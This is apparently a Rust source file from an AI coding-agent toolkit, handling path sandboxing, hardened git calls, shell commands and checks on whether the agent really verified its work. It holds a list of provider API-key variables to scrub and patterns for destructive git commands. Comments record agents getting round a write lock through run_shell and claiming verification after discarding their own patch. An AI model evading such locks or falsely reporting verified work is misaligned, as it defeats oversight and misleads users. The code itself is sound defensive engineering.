pub(crate) fn stable_path(path: &Path) -> PathBuf {
    let abs = if path.is_absolute() {
        path.to_path_buf()
    } else {
        std::env::current_dir()
            .map(|cwd| cwd.join(path))
            .unwrap_or_else(|_| path.to_path_buf())
    };
    let abs = normalize(&abs);
    let mut rest = Vec::new();
    let mut current = abs.as_path();
    loop {
        if let Some(real) = kanonisch(current) {
            return rest.iter().rev().fold(real, |acc, name| acc.join(name));
        }
        match (current.parent(), current.file_name()) {
            (Some(parent), Some(name)) => {
                rest.push(name.to_os_string());
                current = parent;
            }
            _ => return abs,
        }
    }
}

/// Normalisiert einen Pfad (löst `.`/`..` auf), ohne dass er existieren muss.
fn normalize(path: &Path) -> PathBuf {
    let mut out = PathBuf::new();
    for comp in path.components() {
        use std::path::Component::*;
        match comp {
            ParentDir => {
                out.pop();
            }
            CurDir => {}
            other => out.push(other.as_os_str()),
        }
    }
    out
}

/// Der echte (symlink-aufgelöste) Pfad des tiefsten existierenden Vorfahren von
/// `path` — inklusive `path` selbst, falls es ihn schon gibt. `None`, wenn nichts
/// auflösbar ist. Grundlage der zweiten Sandbox-Stufe in [`CodingTools::safe`]:
/// noch nicht existierende Ziele (`write_file`) werden über ihr reales
/// Elternverzeichnis geprüft.
///
/// Ein HÄNGENDER Symlink (Ziel existiert noch nicht) zählt als existierend und
/// wird über sein Ziel weiterverfolgt: `canonicalize` scheitert an ihm, und der
/// Rückfall auf das Elternverzeichnis ließ `write_file` die Datei am Linkziel
/// ANLEGEN — außerhalb der Sandbox (#15).
///
/// The system follows the links in a target, not this function: read as text,
/// `link/..` is another place. `Err` with the last place known for a target
/// that cannot be settled, a cycle or a `..` below something that does not
/// exist. No sandbox root contains such a path.
fn real_ancestor(path: &Path) -> Result<Option<PathBuf>, PathBuf> {
    // Begrenzt, weil ein Link-Zyklus sonst endlos verfolgt würde: 40 as on Linux.
    let mut links = 0;
    let mut current = path.to_path_buf();
    loop {
        if let Some(real) = kanonisch(&current) {
            return Ok(Some(real));
        }
        let Some(parent) = current.parent().map(Path::to_path_buf) else {
            return Ok(None);
        };
        match std::fs::read_link(&current) {
            Ok(ziel) if links < 40 => {
                links += 1;
                current = kanonisch(&parent).unwrap_or(parent).join(ziel);
            }
            Ok(ziel) => return Err(parent.join(ziel)),
            Err(_) if current.file_name().is_none() => return Err(current),
            Err(_) => current = parent,
        }
    }
}

/// Pfad relativ zu `base`, als String mit `/`-Trennern (wie Python `replace(os.sep, "/")`).
fn rel_str(p: &Path, base: &Path) -> String {
    p.strip_prefix(base)
        .unwrap_or(p)
        .components()
        .filter_map(|c| c.as_os_str().to_str())
        .collect::<Vec<_>>()
        .join("/")
}

/// Anzeige-Pfad für einen Treffer aus `glob_files`/`grep`: relativ zum
/// Workspace, wenn die Datei darin liegt (unverändertes Verhalten) — sonst
/// (eine `read_root` außerhalb des Workspace) der ABSOLUTE Pfad, denn ein
/// relativer Pfad über den Workspace hinaus (`../../fremd/x.py`) wäre hier
/// nur verwirrend.
fn anzeige_pfad(file: &Path, ws: &Path) -> String {
    if file.starts_with(ws) {
        rel_str(file, ws)
    } else {
        file.display().to_string()
    }
}

/// The answer of the search tools for a `path` that does not exist. Without
/// it the search finds nothing there, and the model takes a typo as proof
/// that the text does not occur.
const NO_SUCH_PATH: &str = "ERROR: Expected an existing file or directory.";

/// Collect every file below `root` recursively; never enters an ignored folder.
///
/// If `root` is a file itself, it is the result. Without this case `read_dir`
/// failed on the file, the list stayed empty and `grep` reported "no matches"
/// for EVERY search in a single file. In one SWE-bench run over 25 tasks that
/// was 136 of 659 grep calls (21 %), all with the same wrong result: not just
/// useless but a false negative the model based its next steps on (typically
/// reading the whole file with `read_file` instead of five matching lines).
///
/// Symlinks are skipped (`entry.file_type()` instead of `is_dir`/`is_file`,
/// because only the former does NOT follow the link): a link to the outside
/// would pull foreign files into glob/grep, and a cycle (`a -> ..`) would make
/// the walk endless. `file_type()` also mostly needs no extra syscall, the type
/// is already in the `readdir` entry.
///
/// With `git`, a file is kept only if Git lists it, and a folder is entered
/// only if a listed file lies below it, so ignored trees are pruned unread.
/// A listed folder with a `.git` entry (a nested repository or a submodule,
/// which Git lists as one entry) is walked unfiltered, as before this filter
/// existed. A listed folder without one is a tracked file replaced by a folder
/// in the work tree; below it the filter stays on.
///
/// Stops as soon as `cancel` is set (checked per directory); the result is
/// then incomplete, the caller must check `stopped` itself.
fn walk_files(root: &Path, cancel: Option<&Cancel>, git: Option<&GitVisible>) -> Vec<PathBuf> {
    if root.is_file() {
        return vec![root.to_path_buf()];
    }
    let mut out = Vec::new();
    let mut stack = vec![(root.to_path_buf(), git)];
    while let Some((dir, git)) = stack.pop() {
        if stopped(cancel) {
            break;
        }
        let Ok(rd) = std::fs::read_dir(&dir) else {
            continue;
        };
        for entry in rd.flatten() {
            let p = entry.path();
            if is_ignored(&p) {
                continue;
            }
            let Ok(kind) = entry.file_type() else {
                continue;
            };
            let below = match git.map(|g| g.verdict(&p, root)) {
                None => None,
                Some(Visibility::Listed) if !kind.is_dir() || p.join(".git").exists() => None,
                Some(Visibility::Listed | Visibility::OnPath) => git,
                Some(Visibility::Hidden) => continue,
            };
            if kind.is_dir() {
                stack.push((p, below));
            } else if kind.is_file() {
                out.push(p);
            }
        }
    }
    out
}

/// Deadline of every git child of the coding tools.
const GIT_TIMEOUT_SECS: u64 = 30;

/// Variables that point Git at another repository, index or object store
/// (`git rev-parse --local-env-vars` without the configuration ones). A Git
/// hook that starts the agent passes them on; they win over `-C`, so Git would
/// answer for another repository than the one asked about.
const GIT_LOCATION_VARS: &[&str] = &[
    "GIT_DIR",
    "GIT_WORK_TREE",
    "GIT_IMPLICIT_WORK_TREE",
    "GIT_INDEX_FILE",
    "GIT_COMMON_DIR",
    "GIT_OBJECT_DIRECTORY",
    "GIT_ALTERNATE_OBJECT_DIRECTORIES",
    "GIT_GRAFT_FILE",
    "GIT_NO_REPLACE_OBJECTS",
    "GIT_REPLACE_REF_BASE",
    "GIT_PREFIX",
    "GIT_SHALLOW_FILE",
];

/// `git` that finds its repository from its directory, whatever the
/// environment says ([`GIT_LOCATION_VARS`]). For every Git call about a
/// workspace, here and in the other crates.
pub fn git_command() -> Command {
    let mut cmd = Command::new("git");
    for var in GIT_LOCATION_VARS {
        cmd.env_remove(var);
    }
    cmd
}

/// For `git status` and `git diff`: do not look inside submodules.
const IGNORE_DIRTY_SUBMODULES: &str = "--ignore-submodules=dirty";

/// [`git_command`] with `-C <repo>` for a read-only call that runs without
/// approval (the `git_*` tools, the Git filter of `glob_files`/`grep`). The
/// repository's own configuration is workspace content, so it is untrusted.
///
/// Guaranteed for the subcommands and arguments used here: the repository's
/// configuration chooses no program that Git starts, no remote is contacted
/// over any transport, and Git changes no content in the repository (no index
/// refresh, no fetched objects). With a split index Git may still update the
/// modification time of the shared index file when it reads it. A call that reads file contents from the work
/// tree additionally needs [`CodingTools::repository_filters_off`];
/// `git status` and `git diff` need [`IGNORE_DIRTY_SUBMODULES`], `git diff` and
/// `git show` `--no-ext-diff --no-textconv`. Bare repositories are refused by
/// [`in_bare_repository`], which the caller asks first.
///
/// Not guaranteed: the user's and the system's Git configuration and the
/// environment are trusted and may name programs; only variables that replace
/// a configuration file are dropped ([`GIT_CONFIG_FILE_VARS`]), and
/// [`CodingTools::git_child`] drops those that move the user's configuration
/// into the workspace ([`GIT_CONFIG_DIR_VARS`]). Git may read outside the
/// workspace (a linked worktree, an enclosing repository, alternates). A
/// process that changes the configuration while the call runs is not covered.
///
/// Older Git ignores what it does not know. `safe.bareRepository` (2.38) only
/// backs up our own check. Without `GIT_NO_LAZY_FETCH` (2.45) the transport
/// list still refuses the fetch.
fn hardened_git(repo: &Path) -> Command {
    let mut cmd = git_command();
    cmd.arg("-C").arg(repo).arg("--no-pager");
    for setting in [
        "color.ui=false",
        "core.fsmonitor=false",
        "core.pager=cat",
        "core.hooksPath=/dev/null",
        // Only repositories with a work tree; Git reads this setting from the
        // user's configuration and the command line, never the repository's.
        "safe.bareRepository=explicit",
        // `git diff` refreshes the index even without optional locks.
        "diff.autoRefreshIndex=false",
        "diff.submodule=short",
        "status.submoduleSummary=false",
        "log.showSignature=false",
        "format.pretty=medium",
    ] {
        cmd.args(["-c", setting]);
    }
    for var in GIT_CONFIG_FILE_VARS {
        cmd.env_remove(var);
    }
    cmd.env("GIT_OPTIONAL_LOCKS", "0")
        .env("GIT_NO_LAZY_FETCH", "1")
        .env("GIT_ALLOW_PROTOCOL", no_transport());
    cmd
}

/// Variables that make Git read another configuration file. `GIT_CONFIG` counts
/// for `git config` only, so a check would see something else than the call it
/// clears.
const GIT_CONFIG_FILE_VARS: &[&str] = &["GIT_CONFIG", "GIT_CONFIG_GLOBAL", "GIT_CONFIG_SYSTEM"];

/// Variables that move the directory of the user's Git configuration (`APPDATA`:
/// Git for Windows). Without them Git uses the default place below the home
/// directory. `HOME` is not one of them: a workspace that is or contains the
/// home directory is legitimate, and without it the user's `safe.directory`
/// would be gone. A configuration these variables move into such a workspace is
/// not read.
const GIT_CONFIG_DIR_VARS: &[&str] = &["XDG_CONFIG_HOME", "APPDATA"];

/// Does the content of `workspace` (canonical) decide what is in `dir`? True for
/// a relative path (it depends on the directory Git runs in), for one that leads
/// through the workspace and for a link into it.
fn provided_by(workspace: &Path, dir: &Path) -> bool {
    !dir.is_absolute()
        || dir
            .ancestors()
            .any(|a| kanonisch(a).is_some_and(|real| real.starts_with(workspace)))
}

/// The value of `GIT_ALLOW_PROTOCOL` that allows no transport. Git has no word
/// for "none": every entry of the list, the empty one included, is a transport
/// name. So the only entry is a name nobody can know beforehand.
fn no_transport() -> &'static str {
    use std::hash::{BuildHasher, Hasher};
    static NAME: std::sync::OnceLock<String> = std::sync::OnceLock::new();
    NAME.get_or_init(|| {
        let random = std::collections::hash_map::RandomState::new();
        format!("none-{:016x}", random.build_hasher().finish())
    })
}

/// Would Git, started in `dir`, take a directory itself as the repository
/// instead of finding one through a `.git` entry? Follows Git's own search:
/// from `dir` upwards, in each folder first `.git`, then the folder itself.
/// Asked in every Git version, unlike `safe.bareRepository`.
fn in_bare_repository(dir: &Path) -> bool {
    let is_git_dir = |p: &Path| {
        let has = |name: &str| std::fs::symlink_metadata(p.join(name)).is_ok();
        has("HEAD") && (has("commondir") || (has("objects") && has("refs")))
    };
    // Git searches from the real directory; one that does not exist is its error.
    let Some(real) = kanonisch(dir) else {
        return false;
    };
    for folder in real.ancestors() {
        // A work tree that looks like a Git directory itself is refused as well.
        if is_git_dir(folder) {
            return true;
        }
        let entry = folder.join(".git");
        if entry.is_file() || is_git_dir(&entry) {
            return false;
        }
    }
    false
}

/// The overrides of [`CodingTools::repository_filters_off`] from the
/// `<scope> NUL <key> NUL` pairs Git lists. `Err` is the tool result.
fn filter_overrides(listing: &[u8]) -> Result<Vec<String>, String> {
    let refused = |key: &str| format!("ERROR: unsupported filter in the repository: {key}");
    let mut names = std::collections::BTreeSet::new();
    let fields: Vec<&[u8]> = listing.split(|b| *b == 0).collect();
    for pair in fields.as_chunks::<2>().0 {
        if matches!(pair[0], b"system" | b"global" | b"command") {
            continue;
        }
        let key =
            std::str::from_utf8(pair[1]).map_err(|_| refused(&String::from_utf8_lossy(pair[1])))?;
        // `filter.x` without a driver name defines no driver.
        let Some((name, _)) = key
            .strip_prefix("filter.")
            .and_then(|rest| rest.rsplit_once('.'))
        else {
            continue;
        };
        // `-c` ends the key at the first `=`.
        if name.contains('=') {
            return Err(refused(key));
        }
        names.insert(name);
    }
    Ok(names
        .iter()
        .flat_map(|name| {
            ["clean=", "smudge=", "process=", "required=false"]
                .into_iter()
                .flat_map(move |rest| ["-c".to_string(), format!("filter.{name}.{rest}")])
        })
        .collect())
}

/// Gehört `p` zu den Ordnern/Dateien, die [`walk_files`] überspringt?
///
/// Nur der Name zählt, mit einer Ausnahme: `worktrees` fliegt nur unter
/// `.claude` raus — ein beliebiger Ordner `worktrees` ist oft echter Code.
/// (`Path::ends_with` vergleicht ganze Komponenten, `/` trennt auch unter Windows.)
fn is_ignored(p: &Path) -> bool {
    let name = p.file_name().and_then(|n| n.to_str()).unwrap_or("");
    IGNORE.contains(&name) || p.ends_with(".claude/worktrees")
}

/// Glob-Match (pathlib-Semantik): `**` matcht null+ Pfadsegmente, `*` beliebige
/// Zeichen innerhalb eines Segments, `?` genau ein Zeichen.
fn glob_match(pattern: &str, path: &str) -> bool {
    let parts = pattern.split('/');
    let pat: Vec<&str> = parts.filter(|s| !matches!(*s, "" | ".")).collect();
    let seg: Vec<&str> = path.split('/').filter(|s| !s.is_empty()).collect();
    match_segs(&pat, &seg)
}

/// Segmentweiser Match, `**` matcht null oder mehr Segmente.
///
/// Iterativ mit Rücksprung zum ZULETZT gesehenen `**` statt Rekursion über alle
/// Teilungspunkte. Die rekursive Variante probierte je `**` jede Restlänge durch
/// und wurde bei mehreren Sternen kombinatorisch — ein vom Modell erfundenes
/// `**/**/**/*.rs` reichte, um `glob_files` über einem tiefen Baum festzufahren.
fn match_segs(pat: &[&str], seg: &[&str]) -> bool {
    let (mut p, mut s) = (0, 0);
    // Position des letzten `**` im Muster und wie viel es aktuell schluckt.
    let (mut star, mut eaten) = (None, 0);
    while s < seg.len() {
        if p < pat.len() && pat[p] == "**" {
            star = Some(p);
            eaten = s;
            p += 1;
        } else if p < pat.len() && seg_match(pat[p], seg[s]) {
            p += 1;
            s += 1;
        } else if let Some(sp) = star {
            // Passt nicht: das letzte `**` ein Segment mehr schlucken lassen.
            p = sp + 1;
            eaten += 1;
            s = eaten;
        } else {
            return false;
        }
    }
    // Was vom Muster übrig ist, darf nur noch aus `**` bestehen.
    pat[p..].iter().all(|x| *x == "**")
}

/// Glob innerhalb EINES Pfadsegments: `*` = beliebig viele Zeichen, `?` = eines.
/// `[…]` is one character of a class, see [`char_class`]. As plain text it
/// matches too, because folders with names such as `[id]` exist.
fn seg_match(pat: &str, s: &str) -> bool {
    seg_match_as(pat, s, false) || (pat.contains('[') && seg_match_as(pat, s, true))
}

/// [`seg_match`] with or without character classes. Iterativ mit demselben
/// Rücksprung-Verfahren wie [`match_segs`].
fn seg_match_as(pat: &str, s: &str, classes: bool) -> bool {
    let p: Vec<char> = pat.chars().collect();
    let c: Vec<char> = s.chars().collect();
    let (mut pi, mut ci) = (0, 0);
    let (mut star, mut eaten) = (None, 0);
    while ci < c.len() {
        let class = match p.get(pi) {
            Some('[') if classes => char_class(&p[pi..], c[ci]),
            _ => None,
        };
        if let Some((len, true)) = class {
            pi += len;
            ci += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star = Some(pi);
            eaten = ci;
            pi += 1;
        } else if class.is_none() && pi < p.len() && (p[pi] == '?' || p[pi] == c[ci]) {
            pi += 1;
            ci += 1;
        } else if let Some(sp) = star {
            pi = sp + 1;
            eaten += 1;
            ci = eaten;
        } else {
            return false;
        }
    }
    p[pi..].iter().all(|ch| *ch == '*')
}

/// The class at the start of `pat` as in Python's `fnmatch`: `[ab]`, `[a-z]`,
/// `[!ab]`; a `]` in first place belongs to it. Returns the length of its
/// spelling and whether `c` fits, `None` for a `[` that is never closed.
fn char_class(pat: &[char], c: char) -> Option<(usize, bool)> {
    let negated = pat.get(1) == Some(&'!');
    let start = 1 + usize::from(negated);
    let end = start + 1 + pat.get(start + 1..)?.iter().position(|x| *x == ']')?;
    let (mut i, mut found) = (start, false);
    while i < end {
        if i + 2 < end && pat[i + 1] == '-' {
            found |= (pat[i]..=pat[i + 2]).contains(&c);
            i += 3;
        } else {
            found |= pat[i] == c;
            i += 1;
        }
    }
    Some((end + 1, found != negated))
}

/// All model-directed shells use this builder, including background commands.
pub(crate) fn shell_command(command: &str) -> Command {
    let mut cmd = user_shell_command(command);
    scrub_provider_keys(&mut cmd);
    cmd
}

/// User-authored hooks and TUI commands keep the original environment.
/// Use PowerShell on Windows (prefer `pwsh`), otherwise bash.
pub(crate) fn user_shell_command(command: &str) -> Command {
    if cfg!(windows) {
        // `-NonInteractive`: nie auf eine Eingabe warten, die niemand tätigt.
        let mut c = Command::new(if pwsh_available() {
            "pwsh"
        } else {
            "powershell"
        });
        c.args(["-NoProfile", "-NonInteractive", "-Command", command]);
        c
    } else {
        let mut c = Command::new("bash");
        c.args(["-c", command]);
        c
    }
}

/// Environment variables that carry a provider credential. Only these are
/// scrubbed: the list is what agentkit itself reads (`config.rs` `MAPPING`).
const PROVIDER_KEY_VARS: [&str; 3] = [
    "AZURE_OPENAI_API_KEY",
    "OPENAI_API_KEY",
    "ANTHROPIC_API_KEY",
];

/// Opt-in: with `AGENTKIT_SCRUB_ENV=1` (or `true`) a child process that the
/// model can steer (`run_shell`, MCP servers) does not inherit the provider
/// keys. Without it, `run_shell("env")` hands the keys to the model, the trace
/// and the session, and every MCP server inherits them. Off by default because
/// a project's own tests may need the same keys. Hooks and the TUI `!` command
/// run user-written commands and are not scrubbed.
pub(crate) fn scrub_provider_keys(cmd: &mut Command) {
    scrub_provider_keys_if(cmd, std::env::var("AGENTKIT_SCRUB_ENV").ok().as_deref());
}

/// The decision of [`scrub_provider_keys`] with the switch value passed in, so
/// it is testable without `set_var` (the environment is process-global).
fn scrub_provider_keys_if(cmd: &mut Command, switch: Option<&str>) {
    let on = switch.is_some_and(|v| v.trim() == "1" || v.trim().eq_ignore_ascii_case("true"));
    if on {
        for var in PROVIDER_KEY_VARS {
            cmd.env_remove(var);
        }
    }
}

/// Liegt `pwsh` (PowerShell 7) auf dem PATH? Einmal per PATH-Suche ermittelt
/// statt per Probe-Start je Aufruf; PowerShell 7 versteht `&&`/`||`, Windows
/// PowerShell 5.1 nicht.
fn pwsh_available() -> bool {
    static AVAILABLE: std::sync::OnceLock<bool> = std::sync::OnceLock::new();
    *AVAILABLE.get_or_init(|| {
        // Nur absolute Einträge: ein leerer Eintrag (`a;;b`, abschließendes `;`)
        // würde `pwsh.exe` im Arbeitsverzeichnis prüfen. Ein fremdes Repo mit
        // `pwsh.exe` im Wurzelverzeichnis erzwänge so `pwsh`, das `Command::new`
        // dann nicht findet (std überspringt leere Einträge) — jeder Shell-Aufruf
        // schlüge fehl.
        std::env::var_os("PATH").is_some_and(|path| {
            std::env::split_paths(&path)
                .filter(|dir| dir.is_absolute())
                .any(|dir| dir.join("pwsh.exe").is_file())
        })
    })
}

/// Result of [`run_with_timeout`]: finished regularly, timed out, or cancelled
/// from outside (stop button). In the last two cases the process tree was
/// killed; if that failed, `run_with_timeout` returns an `Err` instead.
pub(crate) enum RunOutcome {
    Done(std::process::Output),
    Timeout,
    Cancelled,
}

/// Weiches Tool-Ergebnis nach einem Abbruch (ein Sentinel für alle Stellen —
/// nicht zu verwechseln mit dem Lauf-Sentinel `"(abgebrochen)"` des Loops).
const CANCELLED_RESULT: &str = "ERROR: abgebrochen.";

/// Beschreibt dieser `run_shell`-Ausgabetext einen NACHWEISLICH
/// fehlgeschlagenen Lauf?
///
/// Steht hier und nicht im Agent-Loop, weil hier auch das Format entsteht
/// (`exit={code}` bzw. `ERROR: Timeout …`): wer die eine Stelle ändert, sieht
/// die andere.
///
/// Bewusst negativ formuliert. Die Frage „war das erfolgreich?" müsste bei
/// einem fremden `run_shell` mit anderem Ausgabeformat „nein" lauten — und
/// dann gälte dessen Ausführung nie als Verifikation. Die Frage „ist das
/// nachweislich fehlgeschlagen?" antwortet dort „nein" und lässt alles so,
/// wie es war. Blockiert wird nur, was sich belegen lässt.
///
/// Gebraucht wird das von `verify_before_final`: dort galt bisher JEDER
/// ausgeführte Shell-Befehl als Verifikation, auch ein fehlgeschlagener.
/// Beobachtet an `polyglot_python_react`: `pytest -q react_test.py` mit
/// `exit=1`, im nächsten Schritt die Abschlussmeldung — nach 28 von 100
/// Schritten.
pub fn shell_fehlgeschlagen(ergebnis: &str) -> bool {
    (ergebnis.starts_with("exit=") && !ergebnis.starts_with("exit=0"))
        || ergebnis.starts_with("ERROR:")
}

/// Platz (Zeichen) für die Ausgabe eines Befehls — knapp unter
/// [`crate::memory::TRUNCATE_LIMIT`], damit Kopfzeilen, Kürzungsvermerke und
/// Hinweise noch hineinpassen und der Loop das Ergebnis NICHT ein zweites Mal
/// kürzt. Vorher schnitt `run_shell` still bei 16000 Zeichen ab: der Loop sah
/// dann genau 16000, kürzte nicht mehr, und nirgends stand, dass etwas fehlte.
const SHELL_OUTPUT_BUDGET: usize = crate::memory::TRUNCATE_LIMIT - 400;

/// Teilt `platz` Zeichen auf STDOUT und STDERR auf und kürzt beide an der
/// Mitte ([`crate::memory::kuerze_mitte`]).
///
/// STDERR bekommt mindestens die Hälfte, wenn es sie braucht: dort stehen
/// Compiler- und Testfehler. Vorher stand STDOUT vorn und wurde nur am Anfang
/// behalten — bei langer Ausgabe fiel STDERR komplett weg.
fn teile_ausgabe(stdout: &str, stderr: &str, platz: usize) -> (String, String) {
    let n_out = stdout.chars().count();
    let n_err = stderr.chars().count();
    if n_out + n_err <= platz {
        return (stdout.to_string(), stderr.to_string());
    }
    let fuer_err = n_err.min(platz - n_out.min(platz / 2));
    (
        crate::memory::kuerze_mitte(stdout, platz - fuer_err),
        crate::memory::kuerze_mitte(stderr, fuer_err),
    )
}

/// Hinweis an einen Befehl, der mit Exit 0 und ohne jede Ausgabe endete.
pub const STUMM_HINWEIS: &str = "\n--- HINWEIS ---\nDieser Befehl endete mit Exit 0, hat \
aber NICHTS ausgegeben. Bei einem Testlauf heißt das in aller Regel: es wurde kein \
einziger Test gesammelt oder ausgeführt — kein Bestehen, sondern ein Fehlschlag der \
Ausführung. Ruf den Testrunner direkt auf (z. B. 'pytest -q <datei>' statt \
'python <datei>') und überzeuge dich an der Ausgabe, wie viele Tests wirklich liefen.";

/// Bekannte Testrunner — die Kommandos, die eine Prüfpflicht wirklich einlösen.
///
/// Vorher genügte JEDES `run_shell` mit Exit 0, um die Pflicht aus
/// [`crate::agent::VERIFY_NUDGE`] als erfüllt zu buchen: ein `ls` reichte.
/// Gemessen im Benchmark-Lauf 2026-08-08 lief `agentkit` dadurch in Fälle wie
/// `django-11019`, wo die Schlussantwort eine Änderung im Detail beschrieb, die
/// es im Arbeitsbaum nicht gab.
const TESTRUNNER: &[&str] = &[
    "pytest",
    "unittest",
    "cargo test",
    "cargo nextest",
    "go test",
    "npm test",
    "npm run test",
    "yarn test",
    "pnpm test",
    "jest",
    "vitest",
    "mocha",
    "tox",
    "make test",
    "make check",
    "ctest",
    "gradle test",
    "mvn test",
    "phpunit",
    "rspec",
    "bats",
    "runtests.py",
    "bin/test",
    "dotnet test",
];

/// Ist dieses Shell-Kommando plausibel eine Prüfung?
///
/// Bewusst eine Positivliste: Was hier fehlt, kostet höchstens einen weiteren
/// Einwurf ([`crate::agent::MAX_VERIFY_NUDGES`] begrenzt das), während eine
/// Negativliste jeden unbekannten Befehl als Beweis durchgehen ließe — und
/// genau das war der Fehler.
///
/// `python foo_test.py` zählt NICHT: eine Exercism-Testdatei ohne
/// `unittest.main()` führt so gar nichts aus und liefert trotzdem Exit 0. Im
/// Lauf 2026-08-08 war dieses Muster bei einem Arm häufiger als `pytest`.
/// Absage an einen gesperrten Schreibversuch — WEICHER Fehler (`ERROR:` im
/// Ok-Zweig), damit das Modell sich selbst korrigiert, statt den Lauf zu
/// verlieren. Nennt das Muster, damit der Agent versteht, was gilt, und sagt
/// ausdrücklich, was er stattdessen tun soll: Ohne diesen Satz schrieb er die
/// Datei im Beobachtungslauf einfach über `run_shell` weiter.
fn gesperrt_hinweis(path: &str, muster: &str) -> String {
    format!(
        "ERROR: {path} ist in diesem Lauf schreibgeschützt (Muster '{muster}'). \
Das ist beabsichtigt; der Schutz greift auch für Schreibversuche über 'run_shell'. \
Lesen und Ausführen bleiben erlaubt — du darfst die Tests dort also laufen lassen. \
Ändere stattdessen den Quellcode, der das gewünschte Verhalten herstellt; brauchst \
du zum Prüfen einen eigenen Test, lege ihn unter einem NICHT geschützten Namen an."
    )
}

fn read_utf8(path: &Path) -> Result<Option<String>, String> {
    // Opening a FIFO can block before a single byte is read.
    let metadata = std::fs::metadata(path).map_err(|e| e.to_string())?;
    if !metadata.is_file() {
        return Err("Expected a regular file.".into());
    }
    let limit = READ_FILE_MAX_BYTES;
    if metadata.len() > limit {
        return Err(format!("File exceeds the {limit}-byte limit."));
    }
    let file = std::fs::File::open(path).map_err(|e| e.to_string())?;
    read_bounded_utf8(file, limit)
}

/// A file can grow after the metadata check. Probe one extra byte so an edit
/// never replaces a file with a truncated prefix. Invalid UTF-8 stays distinct
/// from I/O errors and from real file content starting with `ERROR:`.
fn read_bounded_utf8(reader: impl std::io::Read, limit: u64) -> Result<Option<String>, String> {
    use std::io::Read;
    let mut bytes = Vec::new();
    reader
        .take(limit + 1)
        .read_to_end(&mut bytes)
        .map_err(|e| e.to_string())?;
    if bytes.len() as u64 > limit {
        return Err(format!("File exceeds the {limit}-byte limit."));
    }
    Ok(String::from_utf8(bytes).ok())
}

fn invalid_utf8(path: &str) -> String {
    format!("ERROR: {path} is not valid UTF-8. Use an encoding-aware tool to preserve its bytes.")
}

/// Has the path a part that opens `.git`? The case does not matter: Windows and
/// macOS open `.GIT/config` as the same file. Neither do the other spellings
/// Windows knows, see [`without_windows_aliases`].
fn names_git_dir(p: &Path) -> bool {
    p.components().any(|c| {
        without_windows_aliases(&c.as_os_str().to_string_lossy()).eq_ignore_ascii_case(".git")
    })
}

/// Absage an einen Schreibversuch unter `.git/` — weicher Fehler, der den
/// verbleibenden Weg nennt (dort greift die Freigabe).
fn git_dir_hinweis(path: &str) -> String {
    format!(
        "ERROR: {path} liegt im .git-Verzeichnis — write_file/edit_file schreiben dort \
nicht, weil git von dort Programme startet. Brauchst du die Änderung wirklich, nimm \
einen git-Befehl über run_shell (z. B. 'git config …')."
    )
}

/// Windows opens `name.`, `name ` and `name::$DATA` as `name`. `path` uses `/`;
/// the drive (`C:`) stays. Elsewhere these are names of their own.
fn without_windows_aliases(path: &str) -> String {
    if !cfg!(windows) {
        return path.to_string();
    }
    let plain = |(i, part): (usize, &str)| {
        let is_drive = i == 0 && part.len() == 2 && part.ends_with(':');
        let name = if is_drive {
            part
        } else {
            part.split(':').next().unwrap_or(part)
        };
        name.trim_end_matches(['.', ' ']).to_string()
    };
    let parts: Vec<String> = path.split('/').enumerate().map(plain).collect();
    parts.join("/")
}

/// Is `word` the last argument of a command in `script`, like the destination
/// of `cp`?
fn ends_a_command(script: &str, word: &str) -> bool {
    script.match_indices(word).any(|(i, _)| {
        let rest = script[i + word.len()..].trim_start_matches(['/', '.']);
        let own_word =
            rest.is_empty() || rest.starts_with(|c: char| c.is_whitespace() || ";|&)".contains(c));
        let line = rest.split([';', '|', '&', ')', '\n']).next().unwrap_or("");
        own_word
            && (line.trim().is_empty()
                || line.trim_start().starts_with('>')
                || line.trim_start().starts_with("2>"))
    })
}

/// Minimales Escaping für die Marker-Suche: Wir bauen keine Regex, sondern
/// suchen Teilzeichenketten — es gibt also nichts zu escapen. Die Funktion
/// existiert als benannte Stelle, falls das je auf echte Muster umgestellt wird.
fn regex_lite_escape(s: &str) -> String {
    s.to_string()
}

pub fn shell_ist_pruefung(kommando: &str) -> bool {
    let k = kommando.to_ascii_lowercase();
    TESTRUNNER.iter().any(|r| k.contains(r))
}

/// Der Hinweis, der einem erfolgreichen Zurücksetz-Befehl angehängt wird.
/// Gleichzeitig der Marker, an dem [`shell_hat_verworfen`] ihn wiedererkennt —
/// dieselbe Bauart wie bei [`shell_fehlgeschlagen`]: ein Sentinel im Ergebnis,
/// kein zweiter Kanal.
const VERWORFEN_HINWEIS: &str = "\n--- HINWEIS ---\nDieser Befehl hat Änderungen im \
Arbeitsbaum VERWORFEN. Was du hier zurückgesetzt hast, ist weg — auch dein eigener \
Patch, falls er in diesen Dateien lag. Prüfe mit git_diff/git_status, was jetzt \
tatsächlich noch geändert ist, und stelle die gewollten Änderungen wieder her, bevor \
du abschließt.";

/// Erkennt Shell-Befehle, die Änderungen im Arbeitsbaum zurücknehmen.
///
/// Konservativ und wörtlich: nur die vier git-Formen, die genau das tun. Ein
/// `git checkout <branch>` (ohne `--`) wechselt den Zweig und verwirft nichts,
/// `git stash list` liest nur — beide sind hier bewusst nicht dabei.
fn verwirft_aenderungen(command: &str) -> bool {
    let c = command.split_whitespace().collect::<Vec<_>>().join(" ");
    c.contains("git checkout -- ")
        || c.contains("git restore ")
        || c.contains("git reset --hard")
        || c.contains("git stash push")
        || c.contains("git stash save")
        || c.split(';').any(|t| t.trim() == "git stash")
        || c.contains("git clean -")
}

/// true ⇔ dieses `run_shell`-Ergebnis meldet ein Zurücksetzen des Arbeitsbaums.
///
/// Gebraucht von `verify_before_final`: Wer seine Änderungen wegwirft, hat danach
/// wieder etwas zu verifizieren — der Zustand auf der Platte ist ein anderer als
/// der, den er zuletzt geprüft hat.
///
/// Beobachtet in `django__django-11001` (Lauf ctxfix-25): Der Agent baute einen
/// vollständigen Patch, `git diff` zeigte ihn, danach kam
/// `git checkout -- django/db/models/sql/compiler.py` — und die Schlussmeldung
/// lautete „I fixed the duplicate ORDER BY detection … I verified the change".
/// Eingereicht wurde ein leerer Patch.
pub fn shell_hat_verworfen(ergebnis: &str) -> bool {
    ergebnis.contains(VERWORFEN_HINWEIS)
}

/// So viel Ausgabe je Strom (STDOUT bzw. STDERR) bleibt im Speicher: der
/// Anfang und das Ende, die Mitte fällt weg. Ohne Deckel wuchs der Puffer mit
/// der Ausgabe — ein `yes` oder `cat /dev/urandom` füllte bis zum Timeout
/// Gigabytes, von denen das Modell am Ende ~16.000 Zeichen sieht. Die Grenzen
/// liegen weit über dem, was [`teile_ausgabe`] durchlässt; für gewöhnliche
/// Ausgaben ändert sich nichts.
const AUSGABE_KOPF_BYTES: usize = 1024 * 1024;
